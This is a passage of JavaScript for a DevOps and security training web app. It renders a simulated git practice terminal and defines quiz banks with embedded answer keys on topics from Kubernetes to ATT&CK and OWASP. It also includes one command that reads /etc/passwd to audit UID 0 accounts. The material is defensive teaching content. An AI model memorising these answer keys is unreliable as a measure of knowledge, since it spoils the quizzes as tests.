      s+='<rect x="'+(x-w/2)+'" y="'+(yy-14)+'" width="'+w+'" height="19" rx="9" fill="'+(r.indexOf('HEAD')===0?'rgba(242,199,68,.18)':'rgba(8,18,26,.9)')+'" stroke="'+(r.indexOf('HEAD')===0?'#f2c744':'#ff8a1f')+'"'+(rem?' stroke-dasharray="4 3"':'')+'/>'+T(x,yy,r,'lbl sm','middle')});
  });
  var W=Math.max(640,X(list[list.length-1]||0)+80),H=Math.max(200,84+maxL*100+70);
  return '<svg viewBox="0 0 '+Math.max(W,56+maxG*118+80)+' '+H+'" style="min-width:'+Math.max(W,56+maxG*118+80)+'px" width="100%" role="img" aria-label="Commit graph">'+s+'</svg>';
}
function gpAreas(){
  var ht=hTree(),wk=[],st=[],k;
  for(k in GP.files){var cls=GP.idx[k]===undefined?'un':(GP.idx[k]!==GP.files[k]?'mod':'');wk.push('<li class="'+cls+'">'+esc(k)+(cls==='un'?' <em>untracked</em>':(cls==='mod'?' <em>modified</em>':''))+'</li>')}
  for(k in GP.idx)if(ht[k]!==GP.idx[k])st.push('<li class="stg">'+esc(k)+(ht[k]===undefined?' <em>new</em>':' <em>changed</em>')+'</li>');
  for(k in ht)if(GP.idx[k]===undefined)st.push('<li class="stg">'+esc(k)+' <em>deleted</em></li>');
  var hc=GP.commits[hid()];
  return '<div class="gpa"><h4>Working directory</h4><ul>'+(wk.join('')||'<li class="emp">empty</li>')+'</ul></div><div class="gpa"><h4>Staging area</h4><ul>'+(st.join('')||'<li class="emp">nothing staged</li>')+'</ul></div><div class="gpa"><h4>Repository</h4><ul><li>'+(GP.det?'detached':esc(GP.head))+' · '+Object.keys(anc(hid())).length+' commits</li><li class="emp">'+esc(hid().slice(0,7))+' '+esc(hc.m)+'</li></ul></div>';
}
function gpRender(){
  if(!gpBuilt)return;
  var o=$('#gpout');
  o.innerHTML=GP.log.map(function(l){return l.k==='c'?'<div class="gln c"><span class="pp">'+esc(l.p||'$')+'</span> '+esc(l.t)+'</div>':'<div class="gln '+l.k+'">'+esc(l.t)+'</div>'}).join('');
  o.scrollTop=o.scrollHeight;
  $('#gpp').textContent=gpPrompt();
  $('#gpgraph').innerHTML=gpGraph();$('#gpareas').innerHTML=gpAreas();
  var nd=GPM.filter(function(m){return GP.mdone&&GP.mdone[m[0]]}).length,nxt=true;
  $('#gpmis').innerHTML='<h3 class="ph">Missions <small>'+nd+' of '+GPM.length+' done</small></h3><ol class="gpm">'+GPM.map(function(m){var d=GP.mdone&&GP.mdone[m[0]],cur=!d&&nxt;if(!d)nxt=false;return '<li class="'+(d?'done':(cur?'now':''))+'"><span class="lck">'+(d?'✓':'○')+'</span><span><b>'+esc(m[1])+'</b><small>'+esc(m[2])+(cur?'<br><code>'+esc(m[3])+'</code>':'')+'</small></span></li>'}).join('')+'</ol>';
}
function gpBuild(){
  gpBuilt=true;
  $('#gp').innerHTML='<div class="labhead"><h2>Git Practice</h2><p>A safe practice repo. Type real git commands and watch the three areas and the commit graph change. Nothing here touches your real repositories.</p></div>'+
   '<div class="gpgrid"><div class="gpleft"><div class="gpterm"><div class="gpout" id="gpout" role="log" aria-live="polite" aria-label="Terminal output"></div><div class="gpin"><span id="gpp" class="pp"></span><input id="gpin" type="text" autocomplete="off" autocapitalize="off" autocorrect="off" spellcheck="false" aria-label="Type a command"></div></div>'+
   '<div class="gpq" role="group" aria-label="Quick commands">'+['git status','git add .','git log --oneline','git branch','ls','git diff'].map(function(q){return '<button class="btn lpb" type="button" data-gpq="'+esc(q)+'">'+esc(q)+'</button>'}).join('')+'<button class="btn lpb" type="button" data-gpteam="1">Simulate a teammate push</button></div>'+
   '<div class="gpareas" id="gpareas"></div><div class="panel"><h3 class="ph">Commit graph <small>(HEAD is yellow, dashed = origin)</small></h3><div class="gpg" id="gpgraph"></div></div></div>'+
   '<div class="gpright"><section class="panel" id="gpmis"></section><section class="panel"><h3 class="ph">Cheat sheet</h3><div class="tw"><table class="tb"><thead><tr><th>Command</th><th>What it does</th></tr></thead><tbody>'+GPHELP.map(function(h){return '<tr><td><code>'+esc(h[0])+'</code></td><td>'+esc(h[1])+'</td></tr>'}).join('')+'</tbody></table></div></section>'+
   '<div class="lrow"><button class="btn" type="button" id="gpreset">Reset practice repo</button></div></div></div>';
}
function showGP(fromH){
  clearTimers();hideGame();gpOn=true;$('.app').classList.add('gp');
  if(!GP)GP=gpLoad();if(!gpBuilt)gpBuild();
  renderStatic();gpMissions(false);gpRender();
  if(!fromH){try{history.replaceState(null,'','#gitlab')}catch(e){location.hash='gitlab'}}
  try{window.scrollTo(0,0)}catch(e){}
}
function hideGP(){if(!gpOn)return;gpOn=false;$('.app').classList.remove('gp')}
document.addEventListener('click',function(e){
  if(!gpOn)return;var t=e.target.closest?e.target.closest('button'):null;if(!t){if(e.target.closest&&e.target.closest('.gpterm')){var i=$('#gpin');if(i)i.focus()}return}
  if(t.dataset.gpq){gpExec(t.dataset.gpq);return}
  if(t.dataset.gpteam){
    var rm=GP.remote.main;if(!rm){return}
    var id=hId(),tt=cp(GP.commits[rm].t);tt['team.txt']='Added by a teammate';GP.commits[id]={p:[rm],m:'Add team notes',t:tt,n:++GP.seq,u:0,who:'Sam <sam@example.com>'};GP.remote.main=id;
    GP.log.push({k:'g',t:'Sam pushed a commit to origin/main. Your copy does not know yet. Run git fetch, or git pull.'});gpSave();gpRender();return}
  if(t.id==='gpreset'){if(gpClr){GP=gpFresh();gpClr=0;t.textContent='Reset practice repo';gpSave();gpRender()}else{gpClr=1;t.textContent='Click again to confirm';setTimeout(function(){gpClr=0;t.textContent='Reset practice repo'},3000)}}
});
document.addEventListener('keydown',function(e){
  if(!gpOn||e.target.id!=='gpin')return;var i=e.target;
  if(e.key==='Enter'){var v=i.value;i.value='';gpExec(v);e.preventDefault()}
  else if(e.key==='ArrowUp'){if(gpHi>0)gpHi--;i.value=gpHist[gpHi]||'';e.preventDefault()}
  else if(e.key==='ArrowDown'){if(gpHi<gpHist.length)gpHi++;i.value=gpHist[gpHi]||'';e.preventDefault()}
});

function nav(h){if(location.hash===h)fromHash();else location.hash=h}
/* ---------- landing page, quick checks, completion, notes, tour ---------- */
var hmOn=false;(function(){var t=lsGet("theme",null);if(t==='dark'||t===null){document.documentElement.setAttribute('data-theme','dark');isoTheme()}})();var qzOn=false,QZ=null,tourI=0;
var QUIZ={
python:[["Why create a virtual environment per project?", ["It makes Python faster", "Packages for one project cannot break another", "It is required by Git", "It hides errors"], 1, "Isolation keeps dependencies separate."], ["What must you always pass to requests.get in automation?", ["verify=False", "A timeout", "A proxy", "A cookie"], 1, "Without a timeout a script can hang forever."], ["Where should an API token live?", ["In the script", "In an environment variable or secret store", "In requirements.txt", "In the README"], 1, "Keep secrets out of code and Git."], ["Why avoid subprocess.run with shell=True and user input?", ["It is slower", "Special characters can run extra commands", "It needs root", "It ignores errors"], 1, "The shell interprets the string."], ["What does boto3 DryRun=True do?", ["Deletes nothing and charges nothing at all times", "Checks whether you have permission without making the change", "Runs the call twice", "Ignores permissions"], 1, "A DryRunOperation error means it would have succeeded."], ["What does exit code 0 mean?", ["Failure", "Success", "Timeout", "Warning"], 1, "Non-zero values signal a failure to cron and pipelines."]],
labs:[["Why use a branch and pull request instead of committing to main?", ["It is faster", "It lets changes be reviewed and checked before merging", "Git requires it", "It hides history"], 1, "Review and CI run before main changes."], ["What does terraform plan -out tfplan give you?", ["A bill", "A saved plan so apply does exactly that change", "A backup of the state", "A copy of the provider"], 1, "Apply the saved plan to avoid surprises."], ["A new pod shows ImagePullBackOff. What is the likely cause?", ["Not enough memory", "Wrong image name or tag, or no registry access", "A failed probe", "Too many replicas"], 1, "Kubernetes cannot pull the image."], ["Which command returns a Deployment to its previous working version?", ["kubectl delete deployment", "kubectl rollout undo deployment/web", "kubectl scale", "kubectl expose"], 1, "rollout undo reverts to the last revision."], ["Why bind lab ports to 127.0.0.1?", ["It is faster", "Only your own machine can reach the service", "Docker requires it", "It enables HTTPS"], 1, "Do not expose test dashboards to the network."], ["What should you do at the end of a cloud lab?", ["Leave resources running", "Destroy them and delete any lab access keys", "Share the keys", "Disable MFA"], 1, "Clean up to avoid cost and exposure."]],
arch:[["When should you split a monolith into microservices?", ["Always at the start", "When team or scaling needs outweigh the added complexity", "Never", "When using Docker"], 1, "Split on real pain, not by default."], ["Twelve-factor says configuration belongs in?", ["The code", "The environment", "The database schema", "A shared drive"], 1, "Same build, different environment variables."], ["Why make a queue consumer idempotent?", ["Faster code", "Messages can be delivered more than once", "To avoid logs", "To save memory"], 1, "At-least-once delivery means duplicates."], ["What does a circuit breaker do?", ["Encrypts traffic", "Stops calling a failing dependency for a while", "Balances load", "Caches responses"], 1, "It fails fast and lets the dependency recover."], ["Why add jitter to retries?", ["Looks random", "Avoids all clients retrying at the same moment", "Speeds up the call", "Hides errors"], 1, "Prevents retry storms."], ["Which fits stateless processes?", ["Sessions in process memory", "Sessions in a shared store such as Redis", "Files on local disk", "Sticky servers only"], 1, "Any instance can then serve any request."]],
devsecops:[["What does 'shift left' mean?", ["Move servers", "Find security problems earlier in the lifecycle", "Use left-handed keys", "Delete tests"], 1, "Earlier fixes are cheaper."], ["What does SCA scan?", ["Your own code only", "Third-party dependencies for known vulnerabilities", "Network traffic", "User passwords"], 1, "Software composition analysis."], ["A key was committed to Git by mistake. First action?", ["Delete the commit only", "Revoke and rotate the key", "Ignore it", "Make the repo private"], 1, "Treat it as stolen."], ["What is an SBOM?", ["A build log", "A list of components in the software", "A backup", "A firewall rule"], 1, "A software bill of materials."], ["Why sign container images?", ["Smaller size", "So the cluster can verify they came from your pipeline", "Faster pulls", "Required by Docker"], 1, "Signature plus admission policy."], ["Best way to give a pod cloud access?", ["A static key in an env var", "A role bound to its identity", "Shared root key", "Open permissions"], 1, "Short-lived credentials via identity."]],
sre:[["What is an error budget?", ["Money for tools", "100 percent minus the SLO", "A bug list", "Server cost"], 1, "The allowed amount of unreliability."], ["Roughly how much downtime a month does 99.9 percent allow?", ["4 minutes", "43 minutes", "7 hours", "3 days"], 1, "About 43 minutes."], ["First priority in an incident?", ["Find the root cause", "Restore service for users", "Write the report", "Assign blame"], 1, "Mitigate first, debug later."], ["What does 'blameless' mean?", ["Nobody is responsible", "Focus on system conditions, not on punishing people", "No action items", "No timeline"], 1, "It makes honest reporting possible."], ["What is toil?", ["Heavy hardware", "Manual repetitive work that scales with the service", "A kind of alert", "A deployment type"], 1, "SRE aims to automate it away."], ["Why alert on burn rate?", ["It is cheaper", "It warns when the budget will be spent too soon, without noise from short blips", "It replaces logs", "It needs no SLO"], 1, "Fast burn pages, slow burn tickets."]],
observe:[["Which signal is best for detecting that something is wrong?", ["Metrics", "A single log line", "A git commit", "A diagram"], 0, "Metrics are cheap and ideal for alerts."], ["Why use rate() on a counter?", ["Counters reset daily", "A raw counter only increases; rate shows per-second change", "It adds labels", "It encodes histograms"], 1, "rate() turns a growing total into a speed."], ["Which are the four golden signals?", ["CPU, RAM, disk, network", "Latency, traffic, errors, saturation", "Build, test, ship, run", "Logs, metrics, traces, events"], 1, "From Google's SRE book."], ["What makes a good alert?", ["Fires on any spike", "Symptom-based, urgent and actionable with a runbook", "Sends daily emails", "Triggers on every log error"], 1, "Protect the on-call from noise."], ["What does a trace ID in logs enable?", ["Smaller logs", "Jumping from a log line to the full request path", "Encryption", "Faster builds"], 1, "It links the three pillars."], ["Why avoid user_id as a Prometheus label?", ["It is illegal", "High cardinality explodes storage and memory", "Labels must be numbers", "It is slow to type"], 1, "Use logs or traces for high-cardinality data."]],
deploy:[["Which strategy sends a small share of users to the new version first?", ["Recreate", "Canary", "Blue-green", "Big bang"], 1, "Canary releases limit the blast radius."], ["What is the main benefit of blue-green?", ["Lower cost", "Instant switch and instant rollback", "No testing needed", "Smaller images"], 1, "Two full environments let you flip back at once."], ["In GitOps, how do you roll back?", ["SSH into nodes", "git revert and let the controller sync", "Delete the cluster", "Re-run the build"], 1, "Git history is the source of truth."], ["What does a feature flag separate?", ["Dev and prod", "Deploying code from releasing a feature", "Build and test", "Git and Docker"], 1, "Code can ship turned off."], ["What is drift in GitOps?", ["Slow network", "Live state differing from Git", "A failed build", "A new branch"], 1, "Manual changes cause drift. The controller corrects it."], ["Why plan database migrations as expand, migrate, contract?", ["Looks neat", "Old and new code must both work during a rollout", "Needs less storage", "Avoids indexes"], 1, "Otherwise rollback breaks."]],
ansible:[["What does idempotent mean for an Ansible task?", ["It runs faster", "Running it again changes nothing if the state is already correct", "It needs no inventory", "It uses root"], 1, "Same desired state, same result."], ["How does Ansible connect to Linux servers?", ["Its own agent", "SSH", "FTP", "SNMP"], 1, "It is agentless."], ["When does a handler run?", ["On every task", "Only when notified by a changed task", "At boot", "Never"], 1, "Handlers react to changes."], ["Which flag shows what would change without changing it?", ["--force", "--check --diff", "--verbose", "--limit"], 1, "Dry run first."], ["How do you protect secret variables in Git?", ["Comment them out", "ansible-vault encrypt", "Use plain text", "Rename the file"], 1, "Vault encrypts files."], ["Terraform and Ansible: which does what?", ["Both build networks", "Terraform provisions infrastructure, Ansible configures it", "Ansible provisions, Terraform configures", "Same job"], 1, "They complement each other."]],
actions:[["What is the difference between continuous delivery and continuous deployment?", ["None", "Delivery waits for a manual release decision, deployment releases automatically", "Deployment skips tests", "Delivery uses Docker only"], 1, "Both keep main releasable. Deployment removes the manual gate."], ["Where do workflow files live?", ["/etc/workflows", "Repository root", "The .github/workflows folder", "The Settings page"], 2, ".github/workflows/*.yml"], ["Safest way to give a workflow cloud access?", ["Store an access key in the YAML", "OIDC with a short-lived role", "Share the root key", "Open the bucket"], 1, "OIDC avoids long-lived keys."], ["Why tag images by commit SHA?", ["Looks nice", "You know exactly which code is running", "Required by Docker", "Reduces size"], 1, "Traceability and repeatable rollbacks."], ["What does 'needs' do in a job?", ["Installs dependencies", "Runs the job after others succeed", "Caches files", "Adds secrets"], 1, "It orders jobs."], ["Why pin third-party actions to a commit SHA?", ["Faster", "A tag can be moved, a SHA cannot", "Required for caching", "Cheaper"], 1, "Prevents a compromised update from running."]],
cloud:[["Which model gives you virtual machines to manage yourself?", ["SaaS", "PaaS", "IaaS", "FaaS"], 2, "IaaS: you manage the OS and above."], ["Why run servers in two availability zones?", ["Cheaper", "Survive a data centre failure", "Faster CPU", "Required by law"], 1, "AZs are separate data centres."], ["A subnet is public when?", ["It has a public name", "It has a route to an internet gateway", "It has a NAT gateway", "It is large"], 1, "Public subnet means a route to the IGW."], ["Where should a database normally live?", ["Public subnet", "Private subnet", "Edge location", "Outside the VPC"], 1, "Keep databases unreachable from the internet."], ["Best first step to control cloud costs?", ["Buy more instances", "Tag resources and set budget alerts", "Disable logging", "Use root keys"], 1, "Attribution and alerts first."], ["Under shared responsibility, who secures an S3 bucket's access settings?", ["The provider", "You", "Nobody", "The browser"], 1, "You configure access. The provider secures the service."]],
k8sprod:[["What gives changing pods one stable address?", ["Ingress", "Service", "ConfigMap", "Namespace"], 1, "A Service selects pods by label and provides a stable IP and name."], ["What does a readiness probe do?", ["Restarts the container", "Keeps traffic away until the pod can serve", "Scales pods", "Mounts storage"], 1, "Not ready means removed from Service endpoints."], ["Are Kubernetes Secrets encrypted by default?", ["Yes, always", "No, only base64 encoded; restrict access and enable encryption at rest", "They are deleted after use", "Only in Helm"], 1, "Base64 is encoding, not protection."], ["A pod shows CrashLoopBackOff. First command?", ["kubectl delete node", "kubectl logs POD --previous", "helm install", "kubectl scale"], 1, "Read the previous container logs."], ["Which object scales pods by CPU use?", ["HorizontalPodAutoscaler", "Ingress", "StatefulSet", "ConfigMap"], 0, "The HPA adjusts replicas to a target."], ["What does helm rollback do?", ["Deletes the chart", "Returns a release to an earlier revision", "Updates images", "Creates a namespace"], 1, "Helm keeps release history."]],
compose:[["Why copy package.json before the source code?", ["Looks tidy", "Dependencies layer is cached unless they change", "Required by Docker", "Smaller final image"], 1, "Rarely-changing layers first keeps the cache useful."], ["What does a multi-stage build achieve?", ["Runs many containers", "Ships only the build output in a small final image", "Encrypts the image", "Faster pulls only"], 1, "Compilers and source stay in the build stage."], ["Why avoid the latest tag in production?", ["It is slow", "It can change without notice", "It is private", "Needs root"], 1, "Pin a version or digest for repeatable deployments."], ["How do Compose services reach each other?", ["By IP only", "By service name on the Compose network", "Through the internet", "They cannot"], 1, "Compose creates a network with DNS names."], ["Where should database data live?", ["Inside the container layer", "In a volume", "In the image", "In logs"], 1, "Containers are disposable, volumes persist."], ["First step when a container misbehaves?", ["Rebuild everything", "Read its logs", "Delete volumes", "Reboot the host"], 1, "docker logs shows the application's own error."]],
devops:[["What is the main idea of DevOps?", ["Hiring more testers", "Shared ownership of building and running software plus automation", "Using Kubernetes", "Releasing less often"], 1, "DevOps is culture and practice first, tools second."], ["Which is NOT one of the four DORA keys?", ["Deployment frequency", "Lead time for changes", "Lines of code written", "Time to restore service"], 2, "The four keys measure delivery speed and stability."], ["Best practice for environments?", ["Rebuild the artifact for each one", "Build once, change only configuration", "Edit servers by hand", "Skip staging"], 1, "The same artifact moves through every environment."], ["Why release small changes often?", ["Looks busy", "Smaller changes are easier to test and roll back", "Needs fewer tests", "Avoids monitoring"], 1, "Small batches reduce risk."], ["What is environment drift?", ["Slow network", "Environments becoming different over time", "A deployment strategy", "A Git branch"], 1, "Manual changes cause drift. IaC prevents it."], ["Which stage closes the DevOps loop?", ["Code", "Monitor and feedback", "Build", "Plan only"], 1, "Monitoring and feedback inform the next plan."]],
bash:[["What does the shebang line do?", ["Comments the script", "Chooses the interpreter", "Sets permissions", "Starts cron"], 1, "#!/usr/bin/env bash runs the file with bash."], ["Why quote variables like \"$file\"?", ["Faster", "Spaces and special characters do not break the command", "Needed for numbers", "Hides output"], 1, "Quoting stops word splitting and globbing."], ["What does exit status 0 mean?", ["Failure", "Success", "Warning", "Timeout"], 1, "Zero is success; anything else is an error."], ["What does set -euo pipefail do?", ["Prints help", "Stops on errors, unset variables and failed pipes", "Encrypts script", "Runs in background"], 1, "Strict mode fails fast."], ["Which counts unique IPs correctly?", ["uniq -c | sort", "sort | uniq -c", "sort -c", "count"], 1, "uniq only collapses adjacent lines, so sort first."], ["Best way to ask for a token in a script?", ["Pass as argument", "read -r -s", "echo it", "Hard-code it"], 1, "read -s hides typing and keeps it out of ps and history."]],
attack:[["What is a tactic in ATT&CK?", ["A tool", "The attacker's goal", "A malware name", "A log file"], 1, "Tactics are the why; techniques are the how."], ["T1053.003 is persistence using?", ["Cron", "SSH keys", "Systemd", "DNS"], 0, "Scheduled Task/Job: Cron."], ["Which tactic is Exfiltration?", ["TA0010", "TA0001", "TA0043", "TA0040"], 0, "TA0010 Exfiltration. TA0040 is Impact."], ["A new line in authorized_keys is most like?", ["T1098.004", "T1110", "T1048", "T1496"], 0, "Account manipulation: SSH authorized keys."], ["Why map alerts to techniques?", ["To delete logs", "Shared language and gap finding", "To block ports", "To speed up SSH"], 1, "It standardises reporting and shows detection gaps."], ["Regular small outbound connections map to?", ["Command and Control", "Reconnaissance", "Impact", "Discovery"], 0, "Beaconing is C2 (TA0011)."], ["ATT&CK v19 split Defence Evasion into which two tactics?", ["Stealth and Defence Impairment", "Evasion and Collection", "Hiding and Discovery", "Stealth and Impact"], 0, "TA0005 Stealth (stay hidden) and TA0112 Defence Impairment (switch defences off)."]],
owasp:[["Which is the best defence against SQL injection?", ["Hide the database", "Parameterised queries", "Longer URLs", "Disable logs"], 1, "Parameters keep data separate from the SQL."], ["Changing /orders/1001 to /orders/1002 to see another user's order is?", ["XSS", "IDOR", "CSRF", "DNS tunnelling"], 1, "Insecure direct object reference."], ["Which cookie flag stops script reading the cookie?", ["Secure", "HttpOnly", "SameSite", "Path"], 1, "HttpOnly hides it from JavaScript."], ["Many accounts each tried once with the same password is?", ["Brute force", "Password spraying", "IDOR", "SSRF"], 1, "Spraying avoids lockouts by spreading attempts."], ["What does SSRF let an attacker do?", ["Steal a cookie", "Make the server request internal URLs", "Run a script in a browser", "Change DNS"], 1, "The server fetches an attacker-chosen URL, such as the metadata service."], ["A burst of 404 responses from one IP most likely means?", ["Scanning", "Backups", "Login success", "Normal use"], 0, "Probing for files that do not exist."], ["Which category is new in the OWASP Top 10:2025 for poisoned dependencies and build tools?", ["Software supply chain failures", "Injection", "Insecure design", "Logging failures"], 0, "A03:2025 Software Supply Chain Failures."]],
hardening:[["What should you do before reloading sshd?", ["Nothing", "Run sshd -t", "Reboot", "Delete keys"], 1, "sshd -t checks syntax so a typo does not lock you out."], ["Which firewall default is safest for a server?", ["Allow all inbound", "Deny inbound, allow needed", "Deny outbound only", "No firewall"], 1, "Default deny with specific allows."], ["How many accounts should have UID 0?", ["Any admin", "Only root", "Two", "None"], 1, "Extra UID 0 accounts are as powerful as root."], ["What does noexec on /tmp do?", ["Blocks running programs from it", "Encrypts it", "Makes it read-only", "Hides it"], 0, "It stops dropped payloads from executing there."], ["Why forward logs to another host?", ["Faster boot", "Attackers cannot erase a remote copy", "Less disk", "Required by SSH"], 1, "Local logs are often wiped after a compromise."], ["SELinux blocks something you need. Best action?", ["setenforce 0 permanently", "Read the denial and allow that access", "Delete the policy", "Reinstall"], 1, "Fix the specific rule, keep enforcing."]],
netsec:[["Which layer do ports belong to?", ["Link", "Internet", "Transport", "Application only"], 2, "TCP and UDP (the transport layer) use port numbers to pick the program."], ["Which range is private?", ["8.8.8.0/24", "172.16.0.0/12", "100.0.0.0/8", "203.0.113.0/24"], 1, "RFC 1918 private ranges: 10/8, 172.16/12, 192.168/16."], ["What does an RST reply to a SYN usually mean?", ["Port open", "Port closed", "Firewall dropped it silently", "Encrypted"], 1, "A closed port answers RST. A filtered port gives no answer."], ["Which DNS pattern hints at tunnelling?", ["One short A query", "Very long random subdomains to one domain", "A PTR lookup", "A cached answer"], 1, "Data is encoded in long labels."], ["What does HTTPS hide from a network observer?", ["Destination IP", "Port", "URL path and body", "Timing"], 2, "IPs, ports, SNI and timing remain visible."], ["Regular small connections every 60 seconds to one host look like?", ["Beaconing", "Scanning", "Normal browsing", "Backup"], 0, "Fixed-interval check-ins are a C2 beaconing sign."]],
accounts:[["Which field of /etc/passwd holds the numeric user ID?",["1st","2nd","3rd","7th"],2,"Fields: name, x, UID, GID, comment, home, shell."],["What does x in the second field of /etc/passwd mean?",["The account is disabled","The password hash is stored in /etc/shadow","The user is root","No home folder"],1,"Hashes live in /etc/shadow, which only root can read."],["What does a ! at the start of the hash in /etc/shadow mean?",["Password expired","The password is locked","Weak hash","Admin account"],1,"A leading ! locks the password login."],["Which command adds alice to the docker group without removing other groups?",["usermod -G docker alice","usermod -aG docker alice","groupadd docker alice","useradd -g docker alice"],1,"-a appends. Without it the list of groups is replaced."],["Which UID means root?",["1","100","1000","0"],3,"UID 0 is the superuser, whatever the account is named."],["Which command finds accounts with UID 0?",["awk -F: '$3==0' /etc/passwd","ls /etc/passwd","id root","who"],0,"Field 3 is the UID. There should be only root."],["Why is membership of the docker group risky?",["It slows the system","It is effectively root access","It blocks SSH","It deletes logs"],1,"A docker user can start a container that mounts the host filesystem."],["A user has left the company. What is a good first step?",["Wait for the password to expire","Lock the account and end their sessions, then remove their keys","Delete /home","Change root's name"],1,"usermod -L -e 1, pkill -u user, and remove authorized_keys, then review logs."]],
perms:[["What does 640 mean?",["Owner rw, group r, others none","Everyone rw","Owner r, group rw","Owner rwx"],0,"6 = rw for the owner, 4 = r for the group, 0 = none for others."],["To read /srv/app/data.txt, what must you have on /srv/app?",["Read permission","Write permission","Execute (x) permission","Nothing"],2,"x on every folder in the path lets you reach the file."],["Who can delete a file in a folder?",["Only the file owner always","Anyone with write and execute on the folder (subject to the sticky bit)","Only root","Anyone with read on the file"],1,"Deleting is a folder operation, so folder w and x decide it, unless sticky is set."],["Which umask makes new files 640 and new folders 750?",["022","027","077","002"],1,"666 minus 027 is 640, and 777 minus 027 is 750."],["What does SGID on a folder do?",["Runs programs as root","New files inherit the folder's group","Blocks deletes","Hides the folder"],1,"Used for shared team folders."],["What is a safe way to give one extra user read access to one file?",["chmod 777","Add an ACL entry with setfacl","Make them root","Change the owner to them"],1,"setfacl -m u:name:r file adds a rule without changing owner or group."],["Why is a root-owned SUID program risky?",["It runs slowly","Any flaw in it can give an attacker root","It cannot be deleted","It hides logs"],1,"SUID runs with the owner's rights, so a bug becomes a privilege escalation."],["A service gets Permission denied but the modes look right. What should you check next?",["Reboot","SELinux or AppArmor logs, and the user the service runs as","Delete the file","Use chmod 777"],1,"Mandatory access control and the service account are common hidden causes."]],
fhs:[["Where do you find a service's configuration files?",["/var/log","/etc","/proc","/tmp"],1,"System and service configuration lives in /etc."],["Which folder holds logs such as auth.log and syslog?",["/var/log","/usr/lib","/boot","/srv"],0,"/var holds changing data, and /var/log holds the logs."],["What is special about /proc and /sys?",["They store backups","They are generated by the kernel and not stored on disk","They are only for root","They hold user files"],1,"They are virtual. The kernel builds their contents as you read them."],["A server fails to update because of a full partition. Which folder is a common cause?",["/boot","/dev/null","/proc","/media"],0,"Kernel images pile up in /boot and a full /boot breaks package upgrades."],["What is the difference between / and /root?",["No difference","/ is the top of the tree, /root is the administrator's home folder","/root is the top of the tree","/ is for guests"],1,"/ is the tree root. /root is the home of the root user."],["Which is the safest place to store a custom script that updates will not overwrite?",["/usr/bin","/bin","/usr/local/bin","/proc"],2,"/usr/local is reserved for software you install yourself."]],
files:[["Which path is absolute?",["../etc","etc/hosts","/etc/hosts","~/etc"],2,"Absolute paths start at the root, /."],["What does chmod 640 give?",["Owner rw, group r, others none","Everyone rw","Owner rwx only","Group rw, others r"],0,"6 = rw, 4 = r, 0 = none for owner, group and others."],["What does the sticky bit on /tmp do?",["Hides files","Only a file's owner can delete it","Encrypts files","Makes files executable"],1,"In a shared folder, others cannot delete your files."],["You deleted a huge log but df shows the same space used. Why?",["The disk is broken","A process still has the file open","Hard links are forbidden","tmpfs is full"],1,"Space is freed when the last name and open handle are gone. Check lsof +L1."],["Which link type cannot cross filesystems?",["Symbolic link","Hard link","Both","Neither"],1,"Hard links point to an inode, which is local to one filesystem."],["You enlarged an LVM volume but the free space is unchanged. What is missing?",["A reboot","Resizing the filesystem (lvextend -r, resize2fs or xfs_growfs)","A new user","A symlink"],1,"The filesystem must be grown to use the new volume size."]],
tls:[["Which port does HTTPS use by default?",["22","80","443","3389"],2,"HTTPS uses TCP port 443."],["What does a CA signature on a certificate prove?",["The site is fast","A trusted authority vouches that the key belongs to that name","The site has no bugs","The server is in your country"],1,"The CA signs the certificate so browsers can trust the name and key pairing."],["Why do browsers block a page with an expired certificate?",["The server is offline","They can no longer be sure who they are talking to","The key is too long","DNS failed"],1,"After expiry the certificate is no longer guaranteed valid, so identity can't be trusted."],["Best way to avoid certificate outage?",["Renew by hand when you remember","Automate renewal and alert before expiry","Use HTTP instead","Extend validity to 10 years"],1,"Automation (Let's Encrypt, ACM) plus expiry alerts prevents forgotten renewals."]],
logs:[["Which log line matters most during a brute-force investigation?",["Failed password for root","Accepted password after many failures","Connection closed","Server listening"],1,"A success after many failures from one IP suggests the attacker got in."],["Which command counts failed logins per IP?",["grep Failed auth.log | awk '{print $11}' | sort | uniq -c | sort -nr","ls -l auth.log","chmod 600 auth.log","df -h"],0,"grep, extract the IP field, sort, count with uniq -c, then sort by count."],["Which is a strong SSH hardening step?",["Allow root password login","Use key-based login and disable passwords","Open port 22 to all","Share one key"],1,"Keys plus disabled password login makes guessing useless."],["What does fail2ban do?",["Encrypts disks","Bans IPs after repeated failures","Backs up logs","Renews certificates"],1,"It watches logs and adds firewall rules for offending IPs."]],
ir:[["What should you do first when a host is compromised?",["Wipe it at once","Contain it while keeping evidence","Ignore it","Reboot repeatedly"],1,"Isolate to stop spread but preserve logs and memory for analysis."],["Why rebuild a compromised server instead of cleaning it?",["It is cheaper","You cannot be sure what the attacker left behind","Cleaning is illegal","Rebuilds are slower"],1,"Backdoors may remain, so a clean image is safer."],["What is a blameless postmortem?",["Punishing the person at fault","A review that fixes systems and process","A press release","A backup"],1,"Focus is on how the system allowed the failure."],["Which phase comes before detection?",["Recovery","Preparation","Review","Eradication"],1,"Preparation: runbooks, logging, backups and contacts."]],
iam:[["What does least privilege mean?",["Give everyone admin","Give only the access that is needed","Share one password","Disable logging"],1,"Grant the minimum permissions required, so a compromised account can do little damage."],["No policy allows an action. What happens?",["It is allowed","It is denied","It is delayed","It asks for a password"],1,"Access is denied by default unless a policy explicitly allows it."],["What does MFA add?",["A second proof of identity","More storage","Faster logins","A bigger policy"],0,"A code or key on top of the password, so a stolen password alone is not enough."]],
linux:[["What does permission mode 640 mean?",["Owner rw, group r, others none","Everyone can write","Owner only","Group rw, others r"],0,"6 = rw for the owner, 4 = r for the group, 0 = nothing for others."],["Which command changes a file's permissions?",["chmod","ls","grep","ps"],0,"chmod changes the mode. chown changes the owner."],["Where does Linux keep most logs?",["/var/log","/bin","/tmp/new","/home/bin"],0,"/var/log holds system and service logs, plus the systemd journal."]],
terraform:[["Which command shows what will change without changing anything?",["terraform plan","terraform apply","terraform init","terraform fmt"],0,"plan previews the add, change and destroy counts. Nothing is touched."],["What does the state file record?",["Your passwords","Which real resources Terraform created","The Git history","Server logs"],1,"State maps your code to the real resources it manages."],["Someone edits a resource by hand in the console. What reveals it?",["Nothing","terraform plan shows drift","terraform init","The next Git commit"],1,"Plan compares code, state and the real cloud, so drift appears as a change."]],
